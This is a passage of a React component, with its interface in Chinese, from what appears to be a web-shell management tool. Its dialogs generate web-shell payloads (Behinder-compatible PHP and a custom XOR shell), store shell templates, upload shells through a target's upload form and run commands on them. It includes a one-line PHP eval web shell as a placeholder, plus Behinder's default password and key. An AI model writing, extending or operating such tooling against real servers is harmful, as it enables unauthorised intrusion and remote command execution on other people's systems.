                  </SelectTrigger>
                  <SelectContent>
                    <SelectItem value="default">跟随全局激活</SelectItem>
                    {profiles.map((p) => (
                      <SelectItem key={String(p.id)} value={String(p.id)}>
                        {p.name}
                      </SelectItem>
                    ))}
                  </SelectContent>
                </Select>
              </div>
              <div className="grid gap-1.5">
                <Label htmlFor="unrestricted-task-timeout">超时（秒，0=不限）</Label>
                <Input
                  id="unrestricted-task-timeout"
                  value={tTimeout}
                  onChange={(e) => setTTimeout(e.target.value.replace(/[^\d]/g, ""))}
                  placeholder="0"
                />
              </div>
            </div>
          </div>
          <DialogFooter>
            <Button type="button" variant="outline" onClick={() => setCreateOpen(false)}>
              取消
            </Button>
            <Button type="button" disabled={creatingTask} onClick={() => void createTask()}>
              {creatingTask ? <Spinner /> : <PlusIcon />}
              创建任务
            </Button>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      {/* Generate shell */}
      <Dialog open={genOpen} onOpenChange={setGenOpen}>
        <DialogContent className="max-h-[86vh] overflow-y-auto sm:max-w-2xl">
          <DialogHeader>
            <DialogTitle>生成 Shell 载荷</DialogTitle>
            <DialogDescription>
              选择内置预设或已保存的自定义模板；载荷压缩后存入记录（不落盘明文）。生成后可直接上传并在记录里测试连接、执行命令。
            </DialogDescription>
          </DialogHeader>
          <div className="grid gap-3 sm:grid-cols-2">
            <div className="grid gap-1.5 sm:col-span-2">
              <Label>预设 / 自定义模板</Label>
              <Select value={gTarget} onValueChange={selectGenerateTarget}>
                <SelectTrigger>
                  <SelectValue placeholder="选择生成预设" />
                </SelectTrigger>
                <SelectContent>
                  {presets.map((p) => (
                    <SelectItem key={p.key} value={`preset:${p.key}`}>
                      {p.name}（{p.language} / {p.protocol}）
                    </SelectItem>
                  ))}
                  {templates.map((tpl) => (
                    <SelectItem key={`tpl-${tpl.id}`} value={`template:${tpl.id}`}>
                      自定义：{tpl.name}（{tpl.language} / {tpl.protocol}）
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
              {(selectedPreset || selectedTemplate) && (
                <p className="text-xs text-muted-foreground">
                  {selectedPreset
                    ? `${selectedPreset.description}｜工具：${selectedPreset.tool}｜默认参数：${selectedPreset.param || "（原始请求体）"}`
                    : `${selectedTemplate?.description || "自定义模板"}｜协议：${selectedTemplate?.protocol}`}
                </p>
              )}
              {selectedPreset?.key === "php-behinder" && (
                <p className="text-xs text-muted-foreground">
                  兼容 Behinder v3 PHP 标准壳：密钥 = md5(连接密码) 前 16 位；默认密码 rebeyond → e45e329feb5d925b。
                </p>
              )}
              {selectedPreset?.key === "php-xor" && (
                <p className="text-xs text-amber-600 dark:text-amber-400">
                  注意：这是 ARNOEX 自定义简化 XOR 壳，仅配套本页 xor 协议；原版 Godzilla 使用会话 payload/run 协议，不兼容。
                </p>
              )}
            </div>
            <div className="grid gap-1.5">
              <Label htmlFor="gen-password">密码 / 参数名</Label>
              <Input
                id="gen-password"
                value={gPassword}
                onChange={(e) => setGPassword(e.target.value)}
                placeholder="pass"
              />
            </div>
            <div className="grid gap-1.5">
              <Label htmlFor="gen-key">密钥（xor / behinder）</Label>
              <Input
                id="gen-key"
                value={gKey}
                onChange={(e) => setGKey(e.target.value)}
                placeholder="e45e329feb5d925b"
              />
            </div>
            <div className="grid gap-1.5">
              <Label htmlFor="gen-filename">文件名（可选）</Label>
              <Input
                id="gen-filename"
                value={gFilename}
                onChange={(e) => setGFilename(e.target.value)}
                placeholder="默认 <preset>.<ext>"
              />
            </div>
            <div className="grid gap-1.5">
              <Label htmlFor="gen-name">记录名（可选）</Label>
              <Input
                id="gen-name"
                value={gName}
                onChange={(e) => setGName(e.target.value)}
                placeholder="默认用文件名"
              />
            </div>
            <div className="grid gap-1.5 sm:col-span-2">
              <Label>关联任务</Label>
              <Select value={gTaskId} onValueChange={setGTaskId}>
                <SelectTrigger>
                  <SelectValue />
                </SelectTrigger>
                <SelectContent>
                  <SelectItem value="0">不关联任务（独立）</SelectItem>
                  {tasks.map((t) => (
                    <SelectItem key={t.id} value={t.id}>
                      #{t.id} {t.name || t.description || "未命名"}
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
            </div>
          </div>
          <DialogFooter className="sm:justify-between">
            <div className="flex flex-wrap gap-1.5">
              <Button
                type="button"
                variant="outline"
                size="sm"
                onClick={() => {
                  setGenOpen(false);
                  setTplOpen(true);
                }}
              >
                <PlusIcon />
                自定义模板
              </Button>
              {templates.length > 0 && (
                <span className="self-center text-xs text-muted-foreground">已有 {templates.length} 个模板</span>
              )}
            </div>
            <div className="flex gap-1.5">
              <Button type="button" variant="outline" onClick={() => setGenOpen(false)}>
                取消
              </Button>
              <Button type="button" disabled={generating} onClick={() => void doGenerate()}>
                {generating ? <Spinner /> : <ZapIcon />}
                生成
              </Button>
            </div>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      {/* Custom template */}
      <Dialog open={tplOpen} onOpenChange={setTplOpen}>
        <DialogContent className="max-h-[86vh] overflow-y-auto sm:max-w-2xl">
          <DialogHeader>
            <DialogTitle>自定义 Shell 模板</DialogTitle>
            <DialogDescription>
              正文支持 {"{{password}}"}（参数名/密码）与 {"{{key}}"}（16 字节密钥）占位符，可粘贴任意工具生成的 shell 模板。
            </DialogDescription>
          </DialogHeader>
          <div className="grid gap-3 sm:grid-cols-2">
            <div className="grid gap-1.5">
              <Label>模板名称</Label>
              <Input value={tplName} onChange={(e) => setTplName(e.target.value)} placeholder="如：My PHP Shell" />
            </div>
            <div className="grid gap-1.5">
              <Label>语言</Label>
              <Select value={tplLang} onValueChange={setTplLang}>
                <SelectTrigger>
                  <SelectValue />
                </SelectTrigger>
                <SelectContent>
                  {["php", "jsp", "asp", "aspx"].map((lang) => (
                    <SelectItem key={lang} value={lang}>
                      {lang}
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
            </div>
            <div className="grid gap-1.5">
              <Label>协议</Label>
              <Select value={tplProto} onValueChange={setTplProto}>
                <SelectTrigger>
                  <SelectValue />
                </SelectTrigger>
                <SelectContent>
                  {["raw", "base64", "gzinflate", "xor", "behinder", "cmd"].map((proto) => (
                    <SelectItem key={proto} value={proto}>
                      {proto}
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
            </div>
            <div className="grid gap-1.5">
              <Label>默认参数名</Label>
              <Input value={tplParam} onChange={(e) => setTplParam(e.target.value)} placeholder="pass" />
            </div>
            <div className="grid gap-1.5">
              <Label>扩展名</Label>
              <Input value={tplExt} onChange={(e) => setTplExt(e.target.value)} placeholder="php" />
            </div>
            <div className="grid gap-1.5">
              <Label>说明</Label>
              <Input value={tplDesc} onChange={(e) => setTplDesc(e.target.value)} placeholder="模板来源/用途" />
            </div>
            <div className="grid gap-1.5 sm:col-span-2">
              <Label>模板正文</Label>
              <Textarea
                value={tplContent}
                onChange={(e) => setTplContent(e.target.value)}
                className="min-h-40 font-mono text-xs"
                placeholder={"<?php @eval($_POST['{{password}}']);?>"}
              />
            </div>
          </div>
          {templates.length > 0 && (
            <div className="flex flex-wrap gap-2">
              {templates.map((tpl) => (
                <span
                  key={tpl.id}
                  className="inline-flex items-center gap-1 rounded-full border px-2 py-0.5 text-xs text-muted-foreground"
                >
                  {tpl.name}（{tpl.language}/{tpl.protocol}）
                  <button
                    type="button"
                    className="text-destructive hover:underline"
                    onClick={() => void deleteTemplate(tpl.id)}
                    title="删除模板"
                  >
                    ×
                  </button>
                </span>
              ))}
            </div>
          )}
          <DialogFooter>
            <Button type="button" variant="outline" onClick={() => setTplOpen(false)}>
              取消
            </Button>
            <Button type="button" onClick={() => void saveTemplate()}>
              保存模板
            </Button>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      {/* Edit / register record */}
      <Dialog open={editing !== null} onOpenChange={(open) => !open && setEditing(null)}>
        <DialogContent className="max-h-[86vh] overflow-y-auto sm:max-w-2xl">
          <DialogHeader>
            <DialogTitle>{editing && editing.id > 0 ? `编辑 Shell 记录 #${editing.id}` : "登记已有 Shell"}</DialogTitle>
            <DialogDescription>填写访问地址、协议、参数与密钥；保存后即可测试连接与执行命令。</DialogDescription>
          </DialogHeader>
          {editing && (
            <div className="grid gap-3 sm:grid-cols-2">
              <div className="grid gap-1.5">
                <Label>名称</Label>
                <Input
                  value={editing.name}
                  onChange={(e) => setEditing({ ...editing, name: e.target.value })}
                  placeholder="如：upload x.php"
                />
              </div>
              <div className="grid gap-1.5">
                <Label>URL</Label>
                <Input
                  value={editing.url}
                  onChange={(e) => setEditing({ ...editing, url: e.target.value })}
                  placeholder="http://203.0.113.10/uploads/x.php"
                />
              </div>
              <div className="grid gap-1.5">
                <Label>方法</Label>
                <Input
                  value={editing.method}
                  onChange={(e) => setEditing({ ...editing, method: e.target.value })}
                  placeholder="POST"
                />
              </div>
              <div className="grid gap-1.5">
                <Label>语言</Label>
                <Select value={editing.language} onValueChange={(v) => setEditing({ ...editing, language: v })}>
                  <SelectTrigger>
                    <SelectValue />
                  </SelectTrigger>
                  <SelectContent>
                    {["php", "jsp", "asp", "aspx"].map((lang) => (
                      <SelectItem key={lang} value={lang}>
                        {lang}
                      </SelectItem>
                    ))}
                  </SelectContent>
                </Select>
              </div>
              <div className="grid gap-1.5">
                <Label>协议</Label>
                <Select value={editing.protocol} onValueChange={(v) => setEditing({ ...editing, protocol: v })}>
                  <SelectTrigger>
                    <SelectValue />
                  </SelectTrigger>
                  <SelectContent>
                    {["raw", "base64", "gzinflate", "xor", "behinder", "cmd"].map((proto) => (
                      <SelectItem key={proto} value={proto}>
                        {proto}
                      </SelectItem>
                    ))}
                  </SelectContent>
                </Select>
              </div>
              <div className="grid gap-1.5">
                <Label>参数名</Label>
                <Input
                  value={editing.param}
                  onChange={(e) => setEditing({ ...editing, param: e.target.value })}
                  placeholder="pass"
                />
              </div>
              <div className="grid gap-1.5">
                <Label>密钥（xor / behinder）</Label>
                <Input
                  value={editing.secret_key}
                  onChange={(e) => setEditing({ ...editing, secret_key: e.target.value })}
                  placeholder="16 字节密钥"
                />
              </div>
              <div className="grid gap-1.5">
                <Label>关联任务 ID（0=独立）</Label>
                <Input
                  value={String(editing.task_id)}
                  onChange={(e) => setEditing({ ...editing, task_id: Number(e.target.value.replace(/[^\d]/g, "")) || 0 })}
                />
              </div>
              <div className="grid gap-1.5 sm:col-span-2">
                <Label>执行模板（可选）</Label>
                <Input
                  value={editing.exec_template}
                  onChange={(e) => setEditing({ ...editing, exec_template: e.target.value })}
                  placeholder="占位符 {{b64}} {{cmd}} {{js}} {{cmd_asp}}；留空按语言默认"
                />
              </div>
              <div className="grid gap-1.5 sm:col-span-2">
                <Label>Headers（JSON 对象）</Label>
                <Textarea
                  value={editHeaders}
                  onChange={(e) => setEditHeaders(e.target.value)}
                  className="min-h-16 font-mono text-xs"
                  placeholder='{"Cookie":"a=b"}'
                />
              </div>
              <div className="grid gap-1.5 sm:col-span-2">
                <Label>备注</Label>
                <Textarea
                  value={editing.notes}
                  onChange={(e) => setEditing({ ...editing, notes: e.target.value })}
                  className="min-h-16"
                />
              </div>
            </div>
          )}
          <DialogFooter>
            <Button type="button" variant="outline" onClick={() => setEditing(null)}>
              取消
            </Button>
            <Button type="button" disabled={savingEdit} onClick={() => void saveEdit()}>
              {savingEdit ? <Spinner /> : null}
              保存
            </Button>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      {/* Upload */}
      <Dialog open={uploading !== null} onOpenChange={(open) => !open && setUploading(null)}>
        <DialogContent className="sm:max-w-xl">
          <DialogHeader>
            <DialogTitle>上传 Shell 文件{uploading ? ` #${uploading.id}` : ""}</DialogTitle>
            <DialogDescription>
              multipart/form-data 上传记录内 payload（或 data 目录内的本地文件）到目标接口；成功后把记录 URL 改为上传后的访问地址。
            </DialogDescription>
          </DialogHeader>
          <div className="grid gap-3">
            <div className="grid gap-1.5">
              <Label>上传接口 URL</Label>
              <Input value={upUrl} onChange={(e) => setUpUrl(e.target.value)} placeholder="http://203.0.113.10/upload.php" />
            </div>
            <div className="grid grid-cols-2 gap-3">
              <div className="grid gap-1.5">
                <Label>文件字段名</Label>
                <Input value={upField} onChange={(e) => setUpField(e.target.value)} placeholder="file" />
              </div>
              <div className="grid gap-1.5">
                <Label>上传文件名（可选）</Label>
                <Input value={upFilename} onChange={(e) => setUpFilename(e.target.value)} placeholder="默认文件名" />
              </div>
            </div>
            <div className="grid grid-cols-2 gap-3">
              <div className="grid gap-1.5">
                <Label>附加表单字段（JSON）</Label>
                <Textarea
                  value={upExtra}
                  onChange={(e) => setUpExtra(e.target.value)}
                  className="min-h-16 font-mono text-xs"
                  placeholder="{}"
                />
              </div>
              <div className="grid gap-1.5">
                <Label>附加 Headers（JSON）</Label>
                <Textarea
                  value={upHeaders}
                  onChange={(e) => setUpHeaders(e.target.value)}
                  className="min-h-16 font-mono text-xs"
                  placeholder="{}"
                />
              </div>
            </div>
            <div className="grid gap-1.5">
              <Label>超时（秒）</Label>
              <Input value={upTimeout} onChange={(e) => setUpTimeout(e.target.value.replace(/[^\d]/g, ""))} />
            </div>
          </div>
          <DialogFooter>
            <Button type="button" variant="outline" onClick={() => setUploading(null)}>
              取消
            </Button>
            <Button type="button" disabled={upRunning} onClick={() => void doUpload()}>
              {upRunning ? <Spinner /> : <UploadIcon />}
              上传
            </Button>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      {/* Exec */}
      <Dialog open={execTarget !== null} onOpenChange={(open) => !open && setExecTarget(null)}>
        <DialogContent className="sm:max-w-3xl">
          <DialogHeader>
            <DialogTitle>命令执行{execTarget ? ` · #${execTarget.id} ${execTarget.name}` : ""}</DialogTitle>
            <DialogDescription>
              协议 {execTarget?.protocol}｜参数 {execTarget?.param || "（原始请求体）"}
              {execTarget?.url ? `｜${execTarget.url}` : "｜未填写 URL"}
            </DialogDescription>
          </DialogHeader>
          <div className="max-h-[45vh] min-h-40 overflow-auto rounded-lg border bg-black/90 p-3 font-mono text-xs text-green-200">
            {execLog.length === 0 ? (
              <div className="text-muted-foreground">输入命令并回车 / 点击执行。输出会显示在这里。</div>
            ) : (
              execLog.map((item, idx) => (
                <div key={`${idx}-${item.cmd}`} className="mb-3 last:mb-0">
                  <div className={item.ok ? "text-sky-300" : "text-red-300"}>{"> "}{item.cmd}</div>
                  <pre className="mt-1 whitespace-pre-wrap break-all text-green-200">{item.out || "（无回显）"}</pre>
                </div>
              ))
            )}
          </div>
          <div className="flex gap-2">
            <Input
              value={execCmd}
              onChange={(e) => setExecCmd(e.target.value)}
              onKeyDown={(e) => {
                if (e.key === "Enter" && !e.nativeEvent.isComposing) {
                  e.preventDefault();
                  void runExec();
                }
              }}
              placeholder="whoami"
              className="font-mono"
            />
            <Button type="button" disabled={execRunning || !execCmd.trim()} onClick={() => void runExec()}>
              {execRunning ? <Spinner /> : <PlayIcon />}
              执行
            </Button>
          </div>
        </DialogContent>
      </Dialog>
    </div>
  );
}
